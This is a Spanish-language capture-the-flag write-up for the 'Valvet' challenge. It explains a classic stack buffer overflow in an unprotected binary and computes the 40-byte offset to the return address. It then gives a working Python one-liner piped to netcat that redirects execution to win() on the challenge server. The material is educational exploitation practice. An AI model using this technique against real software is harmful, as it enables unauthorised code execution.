# Valvet

**Categoría:** Explotación (Stack Buffer Overflow) · **Servicio:** `nc challs.crate.nu 32311` · **Binario:** `valvet`

Un reto de desbordamiento de pila clásico de libro: sin PIE ni stack canary. La función vulnerable `checker()` declara un `char buf[32]` y llama a `v_read(buf)`, que lee caracteres en un bucle sin comprobar el tamaño hasta EOF/salto de línea.

## 1. Calcular el salto a `win()`

- Buffer local: `32` bytes.
- `saved RBP`: `8` bytes.
- A partir del offset **`40`** ya estás pisando la dirección de retorno guardada (`saved RIP`).
- Sacando símbolos con `nm valvet` / `objdump -d valvet`, la función objetivo `win()` (que imprime `"Valvets dörr öppnas..."` y lee el fichero de la flag en el servidor) está en la dirección estática **`0x4011f6`**.

Mandando 40 bytes de relleno seguidos de `0x4011f6` en little-endian (`p64(0x4011f6)`), cuando `checker()` ejecuta `leave; ret` salta directo a `win()`.

![Terminal transparente (fondo waifu): buscando win() con nm y objdump](/capturas/waifu_rooftop.jpg)

```console
~/ctf/valvet $ nm valvet | grep -E " (win|checker|v_read)$"
00000000004011b2 T v_read
00000000004011f6 T win
0000000000401240 T checker

~/ctf/valvet $ python3 -c "import sys; sys.stdout.buffer.write(b'A'*40 + (0x4011f6).to_bytes(8, 'little') + b'\n')" | nc challs.crate.nu 32311
> Tack för försöket!
Valvets dörr öppnas...
cratectf{...}
```

## Comprobación

Confirmado en plataforma: al saltar a `0x4011f6` el servidor abre la bóveda e imprime la flag.
